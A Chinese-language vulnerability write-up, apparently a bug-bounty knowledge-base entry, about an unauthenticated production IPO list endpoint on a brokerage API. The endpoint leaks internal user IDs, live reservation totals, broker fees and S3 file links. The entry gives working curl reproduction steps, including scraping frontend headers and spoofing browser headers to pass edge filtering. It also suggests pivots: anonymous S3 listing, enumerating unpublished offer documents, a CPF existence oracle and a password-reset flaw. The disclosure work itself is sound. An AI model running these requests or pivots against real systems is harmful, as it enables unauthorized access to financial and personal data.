# 生产 IPO 列表接口匿名过度暴露（预约簿 / 内部用户标识 / 费率 / 对象存储直链）

## 结论
`GET https://<product>.production.api.<org>.systems/api/v1/IPO/IPO?api-version=1.0`
零 Cookie / 零 JWT / 零 Authorization 返回发行项目全量对象数组（实测 HTTP/2 200，9391 B，
sha256 `3bb4ef15428bab6fef3d8e3d4487b0b4030e33a4a1fb3a3d11c3693609d184dd`）。
响应里除公开产品信息外，含：
- `loginUsuario`（内部用户登录标识；结果顶层与 `arquivos[]` 每条都带）
- `totalPedidos` / `valorTotalReservado`（实时预约簿：笔数与金额）
- `modalidades[].feeCorretora`（券商费率 / 商业条款）
- `arquivos[].link`（指向 `extranet-web-arquivos` S3 桶的发行文件直链）

同主机**单条详情** `GET /api/v1/IPO/{id}` 回 401，证明这是**集合端点漏配会话过滤器**，
不是整机无鉴权。

## 前置条件
- 主机公网 443 可达，.NET/ASP.NET Core 独立 API 网关，业务前缀 `/api/v1/IPO`。
- 零账号、零 Cookie、零 JWT、零 Authorization。
- 需要前端常量头：`X-Web-Version`（随构建版本变化，从 SPA 的 `main-*.js` / chunk 里 grep）
  与 `X-Origin-ID`（32/64 hex，同上取法）。**不要照抄旧值**，构建更新后会失效。
- 必须带浏览器 `Origin` / `Referer`（Akamai 边缘规则，缺头 → 403 / 约 444 B「Access Denied」）。
- 该生产主机直连常被 Akamai 403；本例经平台代理 `127.0.0.1:21115` 出网成功
  （与同集群其它端点相反，**先各测一次直连与走代理**）。

## 复现请求（只读 GET）
```bash
HOST=plataforma-cadastro.production.api.example.systems
FE=https://plataforma.example.com          # 对应前端站点
XV=$(curl -sS "$FE/" | grep -oE 'main[.-][a-z0-9]+\.js' | head -1)   # 取 bundle 名，再从 bundle 里 grep
XWEB=$(curl -sS "$FE/assets/$XV" | grep -oE '"?1\.[0-9]+\.[0-9]+"?' | head -1 | tr -d '"')  # 示例：1.3.14
XORIG=<从同一 bundle grep 出的 hex>

curl -sS -D ipo.hdr -o ipo.json -x http://127.0.0.1:21115 \
  -H 'Accept: application/json, text/plain, */*' \
  -H "X-Web-Version: $XWEB" \
  -H "X-Origin-ID: $XORIG" \
  -H "Origin: $FE" -H "Referer: $FE/" \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36' \
  "https://$HOST/api/v1/IPO/IPO?api-version=1.0"

grep -Ei 'HTTP/|content-type|content-length' ipo.hdr
sha256sum ipo.json
```

解析关键字段：
```bash
python3 - <<'EOF'
import json
d = json.load(open('ipo.json'))
rows = d['results'] if isinstance(d, dict) else d
print('rows =', len(rows))
r = rows[0]
for k in ('numeroOferta','nomeOferta','loginUsuario','totalPedidos','valorTotalReservado',
          'dataInicioReserva','dataEncerramentoReserva'):
    print(k, '=', r.get(k))
print('modalidades[0] =', r.get('modalidades', [{}])[0])
print('arquivos[0]    =', r.get('arquivos', [{}])[0])
EOF
```

实测回显（关键片段，单条发行项目，金额与内部标识按需打码）：
```json
{
  "numeroOferta": 1636,
  "nomeOferta": "<发行项目名称>",
  "loginUsuario": "<REDACTED_INTERNAL_USER_ID>",
  "totalPedidos": 53,
  "valorTotalReservado": 144570.0,
  "dataInicioReserva": "2026-07-06T09:00:00",
  "modalidades": [{
      "feeCorretora": 1.0,
      "valorMinAdesao": 10.0,
      "valorMaxAdesao": 99999.0,
      "dataFimReserva": "2026-11-18T18:00:00"
  }],
  "arquivos": [{
      "nome": "lamina.pdf",
      "link": "https://s3.amazonaws.com/<bucket>/OfertaPublica/1636_Lamina.pdf",
      "loginUsuario": "<REDACTED_INTERNAL_USER_ID>"
  }]
}
```
> `totalPedidos` / `valorTotalReservado` 与 `dataFimReserva` 共同说明抓取时预约窗口内、
> 且预约簿数值是**实时**的（随认购变动），属于内部经营数据。

## 鉴权对照（必做，决定定级话术）
```bash
# 1) 集合端点：匿名 200
# 2) 不存在的单条：应 200 + 约 71B，rowCount=0（证明参数被正常处理，不是避开了查询）
curl ... "https://$HOST/api/v1/IPO/999999?api-version=1.0"

# 3) 存在的单条：应 401 + 74B 会话门槛
curl ... "https://$HOST/api/v1/IPO/1636?api-version=1.0"
# → {"redirecionarLogin":true,"mensagem":"Realizar login","tentativasLogin":0}
```

## 判据
1. 集合：200 + `application/json` + 可解析数组，元素含 `totalPedidos` / `valorTotalReservado` /
   `modalidades[].feeCorretora` / `arquivos[].loginUsuario`；
2. 抓包确认首包即 200，全程无 Cookie / Authorization / X-Hash 等业务鉴权头；
3. 单条详情 401 ⇒ 判定为**集合端点设计性过度暴露**（后端把「详情需登录」的门槛只加在 detail 上）。
   若单条也 200，需重新评估为整机无鉴权，话术升级。

## 失败原因对照
| 现象 | 判断 |
|---|---|
| 403 + 约 440~450 B Access Denied | 缺 Origin/Referer、UA 不似浏览器，或 X-Web-Version / X-Origin-ID 过期 → 去 SPA bundle 重新 grep |
| 404 | 路径前缀/大小写不符（`IPO` 全大写），或该产品线未部署 IPO 模块 |
| 200 但 body 为登录跳转 JSON/HTML | 已补业务鉴权（修复态） |
| 代理页 / 伪 200 | 该集群端点对「直连 vs 走代理」期望不一致：两种姿势各测一次，用 content-length + sha256 对齐 |

## 边界与处置
- 只读 GET，**不写、不提交任何预约**。
- 泄露不含客户 PII（无 CPF/邮箱/电话/持仓），按「商业敏感数据 + 内部人员标识」定级（本例 low）。
- 汇报/入库前把 `loginUsuario`、具体金额按需打码为 `<REDACTED>`；`numeroOferta` 属于公开可查产品编号，可保留。
- 不要声称能凭空改写预约簿：列表只读，写入面需另行确证。

## 横向衍生
`arquivos[].link` 直接暴露桶名与对象命名约定：
`s3://<bucket>/OfertaPublica/{numeroOferta}_{Lamina|Prospecto|Comunicado}.pdf`
⇒ 可核对同桶是否允许匿名 `ListObjectsV2`，以及能否按 `numeroOferta` 递增直取未公开批次的发行文件。
见知识库：`s3-anon-listbucket-per-object-acl-white-label-config-read`、
`s3-anon-ipa-download-flutter-env-plaintext-secrets`。

## 同源（同主机/同集群其它已确认漏配端点）
`/api/v1/Cadastro/assessor`（内部投顾目录，见 `genial-plataforma-cadastro-assessor-unauth-directory-enum`）、
`/api/v1/Cadastro/valida-dados`（CPF/CNPJ/邮箱存在性 oracle）、
`/api/v1/Login/senha/esqueci`（改密令牌无次数限制）。